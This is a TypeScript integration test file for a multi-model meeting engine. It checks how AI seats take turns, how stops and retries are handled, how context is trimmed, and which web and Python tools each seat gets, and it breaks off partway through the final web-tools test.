// The meeting engine against Postgres, with a scripted llmgw. Covers the ruleset (ADR 0005), the control layer
// (ADR 0006) and the server-run rounds (ADR 0010).
import type { Meeting, MeetingEvent, Seat } from "@homestorm/shared";
import { afterAll, beforeEach, describe, expect, it } from "vitest";
import { closeDb, db } from "../db/index.js";
import type { ChatTurn } from "../services/llmgw.js";
import { createStore } from "../services/store.js";
import { hasTestDb, truncateAll } from "../test/db.js";
import { FakeLlm, LlmError } from "../test/fake-llm.js";
import { FakeTools, SEARCH_URLS } from "../test/fake-tools.js";
import { ALEX } from "../test/people.js";
import { Engine, EngineError } from "./engine.js";
import { EventHub } from "./hub.js";
import { ALREADY_DONE } from "./tools.js";

const store = createStore(db);

interface World {
  engine: Engine;
  llm: FakeLlm;
  hub: EventHub;
  meeting: Meeting;
  claude: Seat;
  gpt: Seat;
  ds: Seat;
  events: MeetingEvent[];
  tools: FakeTools;
}

async function world(): Promise<World> {
  const llm = new FakeLlm();
  const hub = new EventHub();
  const tools = new FakeTools();
  const engine = new Engine({
    store,
    llm,
    hub,
    tools,
    viewTokenBudget: 120_000,
    flushIntervalMs: 0,
  });
  // Python is on by default (ADR 0021); off here, so the web tests below see only the web tools. Its own tests turn it on.
  const meeting = (await store.updateMeeting((await store.createMeeting("Caching", ALEX.id)).id, {
    codeAccess: "off",
  })) as Meeting;
  const add = (model: string, ownedBy: Seat["ownedBy"], displayName: string) =>
    store.addSeat({
      meetingId: meeting.id,
      model,
      ownedBy,
      displayName,
      persona: null,
      reasoningEffort: "low",
    });
  const claude = await add("claude-opus-5-5", "anthropic", "Claude Opus 5.5");
  const gpt = await add("gpt-6-luna", "openai-codex", "GPT-6 Luna");
  const ds = await add("deepseek-v4-pro", "deepseek", "DeepSeek V4 Pro");
  const events: MeetingEvent[] = [];
  hub.subscribe(meeting.id, (e) => events.push(e));
  return { engine, llm, hub, meeting, claude, gpt, ds, events, tools };
}

/** Everything a seat was shown after its system prompt, images as "[image]". */
const userText = (turn: ChatTurn) =>
  turn.messages
    .filter((m) => m.role !== "system")
    .map((m) =>
      typeof m.content === "string" || m.content === null
        ? (m.content ?? "")
        : m.content.map((p) => (p.type === "text" ? p.text : "[image]")).join("\n"),
    )
    .join("\n");

async function seatMessages(meetingId: string) {
  const state = await store.getState(meetingId);
  return state?.messages.filter((m) => m.authorKind === "seat") ?? [];
}

async function until(check: () => Promise<boolean> | boolean, ms = 3_000) {
  const end = Date.now() + ms;
  while (Date.now() < end) {
    if (await check()) return;
    await new Promise((r) => setTimeout(r, 5));
  }
  throw new Error("condition not met in time");
}

describe.skipIf(!hasTestDb)("engine (integration)", () => {
  beforeEach(truncateAll);
  afterAll(closeDb);

  it("blind round: every seat answers without seeing the others", async () => {
    const w = await world();
    await w.engine.send(w.meeting.id, {
      text: "Edge or API?",
      mode: "blind",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);

    const answers = await seatMessages(w.meeting.id);
    expect(answers.map((m) => m.status)).toEqual(["done", "done", "done"]);
    expect(answers.every((m) => m.cutoffSeq === 1)).toBe(true);
    expect(new Set(answers.map((m) => m.visibleSeq))).toEqual(new Set([2, 3, 4]));
    expect(w.llm.calls).toHaveLength(3);
    for (const call of w.llm.calls) {
      const seen = userText(call);
      expect(seen).toContain("[Chair]: Edge or API?");
      expect(seen).not.toContain("answer from");
      expect(seen).toContain("All 3 participants answer this independently");
    }
    const state = await store.getState(w.meeting.id);
    expect(state?.rounds[0]?.status).toBe("done");
    expect(state?.meeting.clock).toBe(4);
    expect(answers[0]?.usage?.estimated).toBe(true);
  });

  it("in turn: each seat sees the answers before it", async () => {
    const w = await world();
    await w.engine.send(w.meeting.id, {
      text: "Discuss.",
      mode: "in_turn",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);

    const [first, second, third] = w.llm.calls;
    expect(userText(first!)).toContain("You answer 1st of 3, in turn");
    expect(userText(second!)).toContain("[Claude Opus 5.5]: answer from claude-opus-5-5");
    expect(userText(second!)).toContain("You answer 2nd of 3");
    expect(userText(third!)).toContain("[GPT-6 Luna]: answer from gpt-6-luna");
    const cutoffs = (await seatMessages(w.meeting.id)).map((m) => m.cutoffSeq);
    expect(cutoffs).toEqual([1, 2, 3]);
  });

  it("skips muted seats in rounds but lets the chair ask them directly", async () => {
    const w = await world();
    await store.updateSeat(w.ds.id, { muted: true });
    await w.engine.send(w.meeting.id, {
      text: "Q1",
      mode: "blind",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    expect(w.llm.callsFor("deepseek-v4-pro")).toHaveLength(0);

    const { round } = await w.engine.send(w.meeting.id, {
      text: "",
      mode: "blind",
      targets: [w.ds.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    expect(round?.mode).toBe("single");
    const dsCall = w.llm.callsFor("deepseek-v4-pro")[0];
    // A muted seat still hears everything.
    expect(userText(dsCall!)).toContain("[Claude Opus 5.5]: answer from claude-opus-5-5");
    expect(userText(dsCall!)).toContain("[Floor] The Chair asks you to speak now.");
  });

  it("allows one round at a time, but comments any time", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["thinking..."], hangAfterChunks: true });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await expect(
      w.engine.send(w.meeting.id, {
        text: "Q2",
        mode: "blind",
        targets: "everyone",
        replyTo: null,
      }),
    ).rejects.toMatchObject({ status: 409 });
    const { message } = await w.engine.send(w.meeting.id, {
      text: "Just a note",
      mode: "none",
      targets: "everyone",
      replyTo: null,
    });
    expect(message?.sendMode).toBe("none");
    await w.engine.stop(w.meeting.id);
    await w.engine.waitIdle(w.meeting.id);
  });

  it("stop keeps the partial text hidden until the chair keeps it", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["Partial ", "answer"], hangAfterChunks: true });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await until(async () => (await seatMessages(w.meeting.id))[0]?.content === "Partial answer");
    const msg = (await seatMessages(w.meeting.id))[0]!;
    await w.engine.stop(w.meeting.id, msg.id);
    await w.engine.waitIdle(w.meeting.id);

    const stopped = (await seatMessages(w.meeting.id))[0]!;
    expect(stopped.status).toBe("stopped");
    expect(stopped.content).toBe("Partial answer");
    expect(stopped.visibleSeq).toBeNull();

    // Not visible to the next turn…
    await w.engine.send(w.meeting.id, {
      text: "",
      mode: "blind",
      targets: [w.gpt.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    expect(userText(w.llm.callsFor("gpt-6-luna")[0]!)).not.toContain("Partial answer");

    // …until kept.
    const kept = await w.engine.keep(w.meeting.id, stopped.id);
    expect(kept.status).toBe("done");
    expect(kept.stoppedEarly).toBe(true);
    expect(kept.visibleSeq).not.toBeNull();
    await w.engine.send(w.meeting.id, {
      text: "",
      mode: "blind",
      targets: [w.ds.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    expect(userText(w.llm.callsFor("deepseek-v4-pro")[0]!)).toContain(
      "[Claude Opus 5.5]: Partial answer",
    );
  });

  it("a stop counts even when the client ends the stream quietly on abort", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", {
      chunks: ["Cut off mid"],
      hangAfterChunks: true,
      quietAbort: true,
    });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await until(async () => (await seatMessages(w.meeting.id))[0]?.content === "Cut off mid");
    await w.engine.stop(w.meeting.id);
    await w.engine.waitIdle(w.meeting.id);
    const m = (await seatMessages(w.meeting.id))[0]!;
    expect(m.status).toBe("stopped");
    expect(m.visibleSeq).toBeNull();
  });

  it("stop all skips seats still waiting in an in-turn round", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["Going on"], hangAfterChunks: true });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "in_turn",
      targets: "everyone",
      replyTo: null,
    });
    await until(async () => (await seatMessages(w.meeting.id))[0]?.status === "streaming");
    await w.engine.stop(w.meeting.id);
    await w.engine.waitIdle(w.meeting.id);
    expect((await seatMessages(w.meeting.id)).map((m) => m.status)).toEqual([
      "stopped",
      "skipped",
      "skipped",
    ]);
    expect((await store.getState(w.meeting.id))?.rounds[0]?.status).toBe("stopped");
  });

  it("a rate-limited seat shows the problem, and Retry reruns it on the same view and model", async () => {
    const w = await world();
    w.llm.on(
      "gpt-6-luna",
      { chunks: [], error: new LlmError("rate_limited", "Too many requests", 429) },
      { chunks: ["Recovered answer"] },
    );
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "in_turn",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);

    const [, failed, after] = await seatMessages(w.meeting.id);
    expect(failed?.status).toBe("error");
    expect(failed?.error).toMatchObject({ code: "rate_limited", status: 429 });
    // The round went on to the next seat.
    expect(after?.status).toBe("done");

    await w.engine.retry(w.meeting.id, failed!.id);
    await w.engine.waitIdle(w.meeting.id);
    const retried = (await seatMessages(w.meeting.id))[1]!;
    expect(retried.status).toBe("done");
    expect(retried.content).toBe("Recovered answer");
    const [firstCall, retryCall] = w.llm.callsFor("gpt-6-luna");
    expect(retryCall?.messages).toEqual(firstCall?.messages);
    expect(retryCall?.model).toBe("gpt-6-luna");
  });

  it("calls a seat llmgw says is exhausted, and shows the provider's refusal if it comes", async () => {
    const w = await world();
    w.llm.limitsByModel.set("deepseek-v4-pro", {
      status: "exhausted",
      available: { kind: "balance", amount: 0, currency: "USD" },
    });
    w.llm.on("deepseek-v4-pro", {
      chunks: [],
      error: new LlmError("out_of_allowance", "Insufficient balance", 429),
    });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const ds = (await seatMessages(w.meeting.id)).find((m) => m.seatId === w.ds.id);
    expect(ds?.status).toBe("error");
    expect(ds?.error?.code).toBe("out_of_allowance");
    expect(w.llm.callsFor("deepseek-v4-pro")).toHaveLength(1);
  });

  it("an empty answer is a visible problem, not a blank message", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: [] });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const m = (await seatMessages(w.meeting.id))[0]!;
    expect(m.status).toBe("error");
    expect(m.error?.code).toBe("empty_answer");
    expect(m.error?.message).toContain("output limit (10,240 tokens)");
  });

  it("sends effort Off with only a little thinking room", async () => {
    const w = await world();
    await store.updateSeat(w.ds.id, { reasoningEffort: "off" });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.ds.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const turn = w.llm.callsFor(w.ds.model)[0];
    expect(turn?.reasoningEffort).toBe("off");
    expect(turn?.maxTokens).toBe(10_240); // 2,048 for a Concise answer + 8,192
    const msg = (await seatMessages(w.meeting.id)).at(-1);
    expect(msg?.reasoningEffort).toBe("off");
  });

  it("gives thinking room on top of the answer cap, within the model's limit", async () => {
    const w = await world();
    await store.updateSeat(w.claude.id, { reasoningEffort: "high" });
    await store.updateSeat(w.ds.id, { answerLength: "detailed" });
    w.llm.models = w.llm.models.map((m) =>
      m.id === "gpt-6-luna" ? { ...m, maxTokens: 4_096 } : m,
    );
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    // Concise: 2,048 for the answer, plus 8,192 thinking room at low effort or 32,768 at high.
    // DeepSeek has its own Detailed: 8,192 for the answer, plus 8,192 at low effort.
    expect(w.llm.callsFor("deepseek-v4-pro")[0]?.maxTokens).toBe(16_384);
    expect(w.llm.callsFor("claude-opus-5-5")[0]?.maxTokens).toBe(34_816);
    expect(w.llm.callsFor("gpt-6-luna")[0]?.maxTokens).toBe(4_096);
  });

  it("trims each seat to its own context budget, and saves each view's size", async () => {
    const w = await world();
    await store.updateSeat(w.claude.id, { contextBudget: "small" });
    // Each answer is about 13k tokens by the budget estimate, so three rounds pass Small (32k) but not Standard.
    const long = { chunks: ["x".repeat(40_000)] };
    w.llm.on("claude-opus-5-5", long);
    w.llm.on("gpt-6-luna", long);
    for (const text of ["Q1", "Q2", "Q3"]) {
      await w.engine.send(w.meeting.id, {
        text,
        mode: "blind",
        targets: [w.claude.id, w.gpt.id],
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);
    }
    const third = (await seatMessages(w.meeting.id)).slice(-2);
    const claude = third.find((m) => m.seatId === w.claude.id)!;
    const gpt = third.find((m) => m.seatId === w.gpt.id)!;
    expect(claude.trimmedCount).toBeGreaterThan(0);
    expect(claude.viewTokens).toBeLessThanOrEqual(32_000);
    expect(gpt.trimmedCount).toBe(0);
    expect(gpt.viewTokens).toBeGreaterThan(32_000);
  });

  it("gives each turn the brief from before it started, so Retry rebuilds the same view", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: [] }, { chunks: ["Answer."] });
    expect(await w.engine.setBrief(w.meeting.id, "Facts v1")).not.toBeNull();
    expect(await w.engine.setBrief(w.meeting.id, "  Facts v1 ")).toBeNull();
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const failed = (await seatMessages(w.meeting.id))[0]!;
    expect(failed.status).toBe("error");

    await w.engine.setBrief(w.meeting.id, "Facts v2");
    await w.engine.retry(w.meeting.id, failed.id);
    await w.engine.waitIdle(w.meeting.id);
    const retried = w.llm.callsFor("claude-opus-5-5")[1]!;
    expect(retried.messages[0]?.content).toContain("Facts v1");
    expect(retried.messages[0]?.content).not.toContain("Facts v2");

    await w.engine.send(w.meeting.id, {
      text: "Q2",
      mode: "blind",
      targets: [w.gpt.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const later = w.llm.callsFor("gpt-6-luna")[0]!;
    expect(later.messages[0]?.content).toContain("Facts v2");
    expect(userText(later)).toContain("The Chair updated the meeting brief.");
  });

  it("reply-to quotes the target in the floor note and refuses the author replying to itself", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["Cache at the edge, always."] });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const target = (await seatMessages(w.meeting.id))[0]!;

    await expect(
      w.engine.send(w.meeting.id, {
        text: "",
        mode: "blind",
        targets: [w.claude.id],
        replyTo: target.id,
      }),
    ).rejects.toBeInstanceOf(EngineError);

    await w.engine.send(w.meeting.id, {
      text: "Be harsh.",
      mode: "blind",
      targets: [w.gpt.id, w.ds.id],
      replyTo: target.id,
    });
    await w.engine.waitIdle(w.meeting.id);
    const call = userText(w.llm.callsFor("gpt-6-luna")[0]!);
    expect(call).toContain("[Chair, replying to Claude Opus 5.5]: Be harsh.");
    expect(call).toContain('respond to Claude Opus 5.5\'s message: "Cache at the edge, always."');
    const replies = (await seatMessages(w.meeting.id)).filter((m) => m.replyToId === target.id);
    expect(replies).toHaveLength(2);
  });

  it("unposted minutes stay hidden from every seat", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["## Minutes\nSECRET"] }, { chunks: ["later"] });
    await w.engine.send(w.meeting.id, {
      text: "Q",
      mode: "blind",
      targets: [w.gpt.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    await w.engine.wrapUp(w.meeting.id, { seatId: w.claude.id, kind: "minutes", post: false });
    await w.engine.waitIdle(w.meeting.id);
    expect(userText(w.llm.callsFor("claude-opus-5-5")[0]!)).toContain("Write the meeting minutes");

    const minutes = (await seatMessages(w.meeting.id)).find((m) => m.wrapKind === "minutes");
    expect(minutes).toMatchObject({ status: "done", hiddenFromSeats: true, visibleSeq: null });
    await w.engine.send(w.meeting.id, {
      text: "Next",
      mode: "blind",
      targets: "everyone",
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    for (const call of w.llm.calls.slice(2)) expect(userText(call)).not.toContain("SECRET");
  });

  it("streams deltas with contiguous offsets, then the final message", async () => {
    const w = await world();
    w.llm.on("claude-opus-5-5", { chunks: ["[Claude Opus 5.5]: ", "Hello ", "room"] });
    await w.engine.send(w.meeting.id, {
      text: "Hi",
      mode: "blind",
      targets: [w.claude.id],
      replyTo: null,
    });
    await w.engine.waitIdle(w.meeting.id);
    const deltas = w.events.filter(
      (e): e is Extract<MeetingEvent, { type: "delta" }> => e.type === "delta",
    );
    let offset = 0;
    for (const d of deltas) {
      expect(d.offset).toBe(offset);
      offset += d.text.length;
    }
    // The stray speaker tag is stripped from the saved answer.
    expect((await seatMessages(w.meeting.id))[0]?.content).toBe("Hello room");
    const last = w.events.filter((e) => e.type === "round").at(-1);
    expect(last).toMatchObject({ type: "round", round: { status: "done" } });
  });

  it("after a restart, answers left streaming become stopped and queued turns skipped", async () => {
    const w = await world();
    const round = await store.createRound({
      meetingId: w.meeting.id,
      mode: "in_turn",
      seatIds: [w.claude.id, w.gpt.id],
      promptMessageId: null,
      replyToId: null,
      wrapKind: null,
    });
    await store.insertMessage({
      meetingId: w.meeting.id,
      authorKind: "seat",
      seatId: w.claude.id,
      roundId: round.id,
      status: "streaming",
      content: "half",
    });
    await store.insertMessage({
      meetingId: w.meeting.id,
      authorKind: "seat",
      seatId: w.gpt.id,
      roundId: round.id,
      status: "queued",
    });
    expect(await store.recoverInterrupted()).toEqual({ stopped: 1, skipped: 1, rounds: 1 });
    const [a, b] = await seatMessages(w.meeting.id);
    expect(a).toMatchObject({ status: "stopped", content: "half", error: { code: "interrupted" } });
    expect(b?.status).toBe("skipped");
  });

  describe("Python (ADR 0021)", () => {
    const run = (code: string, id = "run-1") => ({
      id,
      name: "code_run",
      arguments: JSON.stringify({ code }),
    });
    const search = (query: string) => ({
      id: "s-1",
      name: "web_search",
      arguments: JSON.stringify({ query }),
    });
    const pythonOn = (w: World) => store.updateMeeting(w.meeting.id, { codeAccess: "on" });
    const names = (w: World, model: string, i = 0) =>
      w.llm.callsFor(model)[i]?.tools?.map((t) => t.function.name) ?? null;

    it("offers code_run alone to a seat without web tools, and records the run with its output", async () => {
      const w = await world();
      await pythonOn(w);
      w.llm.on(
        w.gpt.model,
        { chunks: [], toolCalls: [run("print(2 + 2)")] },
        { chunks: ["It's 4."] },
      );
      await w.engine.send(w.meeting.id, {
        text: "2+2?",
        mode: "blind",
        targets: [w.gpt.id],
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);

      expect(names(w, w.gpt.model)).toEqual(["code_run"]);
      const [first, second] = w.llm.callsFor(w.gpt.model);
      const intro = String(first?.messages[0]?.content);
      expect(intro).toContain("You have code_run: Python 3.14");
      expect(intro).not.toContain("You have web_search");
      expect(intro).toContain("Up to 6 this turn. Stop once you can answer");
      expect(String(second?.messages.at(-1)?.content)).toBe(
        "Output:\n4\n\n(5 tool calls left this turn.)",
      );
      expect(w.tools.calls.map((c) => c.name)).toEqual(["code_run"]);
      const msg = (await seatMessages(w.meeting.id)).at(-1);
      expect(msg?.content).toBe("It's 4.");
      expect(msg?.toolCalls).toEqual([
        { tool: "code_run", input: "print(2 + 2)", status: "ok", output: "4" },
      ]);
    });

    it("offers only what each seat may use, and never a tool homestorm doesn't run", async () => {
      const w = await world();
      await pythonOn(w);
      w.tools.extraTools = ["future_tool"];
      await store.updateSeat(w.gpt.id, { webAccess: "on" });
      await store.updateSeat(w.claude.id, { webAccess: "on", codeAccess: "off" });
      await store.updateSeat(w.ds.id, { codeAccess: "off" });
      await w.engine.send(w.meeting.id, {
        text: "Q",
        mode: "blind",
        targets: "everyone",
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);
      expect(names(w, w.gpt.model)).toEqual(["web_search", "web_fetch", "code_run"]);
      expect(names(w, w.claude.model)).toEqual(["web_search", "web_fetch"]);
      expect(names(w, w.ds.model)).toBeNull(); // no web, no Python: no tools at all
      expect(String(w.llm.callsFor(w.gpt.model)[0]?.messages[0]?.content)).toContain(
        "searches, page reads and code runs together",
      );
    });

    it("lets a must-search seat with Python run a sum first, with no forced search", async () => {
      const w = await world();
      await pythonOn(w);
      await store.updateSeat(w.gpt.id, { webAccess: "must" });
      w.llm.on(
        w.gpt.model,
        { chunks: [], toolCalls: [run("print(1236 * 1.0625)")] },
        { chunks: ["$1,313.25."] },
      );
      await w.engine.send(w.meeting.id, {
        text: "Total?",
        mode: "blind",
        targets: [w.gpt.id],
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);
      const turns = w.llm.callsFor(w.gpt.model);
      expect(turns[0]?.toolChoice).toBe("auto");
      expect(String(turns[0]?.messages[0]?.content)).toContain(
        "Before you answer, check with a tool: search for facts, or run Python for sums.",
      );
      expect(w.tools.calls.map((c) => c.name)).toEqual(["code_run"]);
      expect((await seatMessages(w.meeting.id)).at(-1)?.content).toBe("$1,313.25.");
    });

    it("but a must-search seat that answers with no tool loses that answer, and must search", async () => {
      const w = await world();
      await pythonOn(w);
      await store.updateSeat(w.gpt.id, { webAccess: "must" });
      w.llm.on(
        w.gpt.model,
        { chunks: ["From memory: gold is $2,000."] },
        { chunks: [], toolCalls: [search("gold price")] },
        { chunks: ["Checked: gold is $1,234.56."] },
      );
      await w.engine.send(w.meeting.id, {
        text: "Gold?",
        mode: "blind",
        targets: [w.gpt.id],
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);
      const turns = w.llm.callsFor(w.gpt.model);
      expect(turns.map((t) => t.toolChoice)).toEqual([
        "auto",
        { type: "function", function: { name: "web_search" } },
        "auto",
      ]);
      // The answer from memory never entered the conversation, and the reader saw it cleared.
      expect(turns[1]?.messages.some((m) => String(m.content).includes("From memory"))).toBe(false);
      const msg = (await seatMessages(w.meeting.id)).at(-1);
      expect(msg?.content).toBe("Checked: gold is $1,234.56.");
      expect(w.events.some((e) => e.type === "text_reset" && e.messageId === msg?.id)).toBe(true);
    });

    it("records a Python error by its last line, for the seat to fix", async () => {
      const w = await world();
      await pythonOn(w);
      w.tools.codeResult = {
        text: "Python raised an error:\nTraceback ...\nZeroDivisionError: division by zero",
        isError: false,
        meta: {
          status: "python_error",
          output: "",
          value: null,
          error:
            "Traceback (most recent call last):\n  File ...\nZeroDivisionError: division by zero",
        },
      };
      w.llm.on(
        w.gpt.model,
        { chunks: [], toolCalls: [run("1/0")] },
        { chunks: ["Can't divide by zero."] },
      );
      await w.engine.send(w.meeting.id, {
        text: "Q",
        mode: "blind",
        targets: [w.gpt.id],
        replyTo: null,
      });
      await w.engine.waitIdle(w.meeting.id);
      expect((await seatMessages(w.meeting.id)).at(-1)?.toolCalls).toEqual([
        {
          tool: "code_run",
          input: "1/0",
          status: "failed",
          detail: "ZeroDivisionError: division by zero",
        },
      ]);
    });

    it("offers no Python in a wrap-up or a poll", async () => {
      const w = await world();
      await pythonOn(w);
      await w.engine.poll(w.meeting.id, { question: "Ship it?", options: [] });
      await w.engine.waitIdle(w.meeting.id);
      expect(w.llm.callsFor(w.gpt.model)[0]?.tools).toBeUndefined();
    });
  });

  describe("polls (ADR 0020)", () => {
    it("asks every unmuted seat at once, privately, for one line, and keeps the poll on the round", async () => {
      const w = await world();
      await store.updateSeat(w.ds.id, { muted: true });
      w.llm.on(w.claude.model, { chunks: ["Choice: Yes · Confidence: 80% · Why: tests pass."] });
      w.llm.on(w.gpt.model, { chunks: ["Choice: No · Confidence: 60% · Why: one bug left."] });
      const { message, round } = await w.engine.poll(w.meeting.id, {
        question: "Ship it this week?",
        options: ["Yes", "No"],
      });
      await w.engine.waitIdle(w.meeting.id);

      expect(message.content).toBe("Ship it this week?\n\nOptions: Yes / No");
      expect(round).toMatchObject({
        mode: "poll",
        poll: { question: "Ship it this week?", options: ["Yes", "No"] },
      });
      expect(round.seatIds.sort()).toEqual([w.claude.id, w.gpt.id].sort());
      const state = await store.getState(w.meeting.id);
      expect(state?.rounds.at(-1)).toMatchObject({
        status: "done",
        poll: { options: ["Yes", "No"] },
      });
      const answers = state?.messages.filter((m) => m.roundId === round.id) ?? [];
      expect(answers.map((m) => m.content).sort()).toEqual([
        "Choice: No · Confidence: 60% · Why: one bug left.",
        "Choice: Yes · Confidence: 80% · Why: tests pass.",
      ]);
      // Blind: both were cut off at the same point, before either answer.
      expect(new Set(answers.map((m) => m.cutoffSeq)).size).toBe(1);
      const floor = String(w.llm.callsFor(w.claude.model)[0]?.messages.at(-1)?.content);
      expect(floor).toContain("[Floor] The Chair is taking a poll");
      expect(floor).toContain("Choice: <exactly one of: Yes | No> · Confidence: <0–100>% · Why:");
      expect(floor).not.toContain("150 to 250 words");
    });

    it("refuses a poll while a round runs, and with no one to ask", async () => {
      const w = await world();
      w.llm.on(w.claude.model, { chunks: ["slow"], delayMs: 50 });
      await w.engine.send(w.meeting.id, {
        text: "Q",
        mode: "blind",
        targets: [w.claude.id],
        replyTo: null,
      });
      await expect(w.engine.poll(w.meeting.id, { question: "Now?", options: [] })).rejects.toThrow(
        EngineError,
      );
      await w.engine.waitIdle(w.meeting.id);
      for (const s of [w.claude, w.gpt, w.ds]) await store.updateSeat(s.id, { muted: true });
      await expect(
        w.engine.poll(w.meeting.id, { question: "Anyone?", options: [] }),
      ).rejects.toThrow("No active seats");
    });
  });

  describe("web tools (ADR 0014)", () => {
    const toolCall = (name: string, args: object, id = `call-${name}`) => ({
      id,
      name,
      arguments: JSON.stringify(args),
    });
    const ask = (w: World, seat: Seat, text = "What's the price of gold?") =>
      w.engine.send(w.meeting.id, {
        text,
        mode: "blind",
        targets: [seat.id],
        replyTo: null,
      });
    const enable = (seat: Seat, webAccess: "on" | "must" = "on") =>
      store.updateSeat(seat.id, { webAccess });
    const roomRule = (w: World, webAccess: "off" | "on" | "must") =>
      store.updateMeeting(w.meeting.id, { webAccess });
    // The chair's search was removed on 2026-11-08 (ADR 0017). Meetings from before still hold its messages, which
    // looked like this.
    const oldChairSearch = async (w: World) =>
      store.insertMessage({
        meetingId: w.meeting.id,
        authorKind: "sources",
        content: 'Results for "gold":\n\n1. [Gold today](https://news.example/gold)',
        status: "done",
        visibleSeq: await store.bumpClock(w.meeting.id),
        toolCalls: [{ tool: "web_search", input: "gold", status: "ok", urls: SEARCH_URLS }],
      });
    const lastMessage = async (w: World) => (await seatMessages(w.meeting.id)).at(-1)!;

    it("offers no tools to a seat that isn't allowed them", async () => {
      const w = await world();
      await ask(w, w.gpt);
      await w.engine.waitIdle(w.meeting.id);
      const [turn] = w.llm.callsFor(w.gpt.model);
      expect(turn?.tools).toBeUndefined();
      expect(w.tools.calls).toEqual([]);
      expect(turn?.messages[0]?.content).not.toContain("web_search");
    });

    it("runs search, then fetch, then saves only the final text as the answer", async () => {
      const w = await world();
      await enable(w.gpt);
      w.llm.on(
        w.gpt.model,
        { chunks: ["Let me check…"], toolCalls: [toolCall("web_search", { query: "gold price" })] },
        { chunks: [], toolCalls: [toolCall("web_fetch", { url: SEARCH_URLS[0] })] },
        { chunks: ["Gold is $1,234.56 ", "[source](https://news.example/gold)."] },
      );
      await ask(w, w.gpt);
      await w.engine.waitIdle(w.meeting.id);

      expect(w.tools.calls.map((c) => c.name)).toEqual(["web_search", "web_fetch"]);
      const turns = w.llm.callsFor(w.gpt.model);
      expect(turns).toHaveLength(3);
      expect(turns[0]?.tools?.map((t) => t.function.name)).toEqual(["web_search", "web_fetch"]);
      expect(turns[0]?.toolChoice).toBe("auto");
      expect(turns[0]?.messages[0]?.content).toContain("You have web_search and web_fetch");
      // The follow-up carries the assistant's request and the result, in the format llmgw takes.
      const second = turns[1]?.messages ?? [];
      expect(second.at(-2)).toMatchObject({
        role: "assistant",
        content: "Let me check…",
        tool_calls: [{ id: "call-web_search", function: { name: "web_search" } }],
      });
      expect(second.at(-1)).toMatchObject({ role: "tool", tool_call_id: "call-web_search" });
      expect(String(second.at(-1)?.content)).toContain("Gold is $1,234.56");
      // The seat knows its budget, and how much of it is left after each call (2026-11-09 tuning).
      expect(turns[0]?.messages[0]?.content).toContain(
        "Up to 6 this turn. Stop once you can answer",
      );
      expect(turns[0]?.messages[0]?.content).toContain(
        "a release candidate or a preview isn't a release",
      );
      expect(String(second.at(-1)?.content)).toMatch(/\(5 tool calls left this turn\.\)$/);
      expect(String(turns[2]?.messages.at(-1)?.content)).toMatch(
        /\(4 tool calls left this turn\.\)$/,
      );

      const msg = await lastMessage(w);
      expect(msg.status).toBe("done");
      expect(msg.content).toBe("Gold is $1,234.56 [source](https://news.example/gold).");
      expect(msg.toolCalls).toEqual([
        { tool: "web_search", input: "gold price", status: "ok", urls: SEARCH_URLS },
        { tool: "web_fetch", input: SEARCH_URLS[0], status: "ok", title: "Page title" },
      ]);
      // The same ID for the turn reaches llmgw and mcpgw, so one Loki query finds both.
      expect(w.tools.calls[0]?.requestId).toBe(msg.requestId);
      expect(turns[0]?.requestId).toBe(msg.requestId);
      // The live view is told the "Let me check…" was only leading up to the call.
      expect(w.events.some((e) => e.type === "text_reset" && e.messageId === msg.id)).toBe(true);
    });

    it("shows other seats what a seat searched and read", async () => {
      const w = await world();
      await enable(w.gpt);
      w.llm.on(
        w.gpt.model,
        { chunks: [], toolCalls: [toolCall("web_search", { query: "gold price" })] },
        { chunks: ["Gold is up."] },
      );
      await ask(w, w.gpt);
      await w.engine.waitIdle(w.meeting.id);
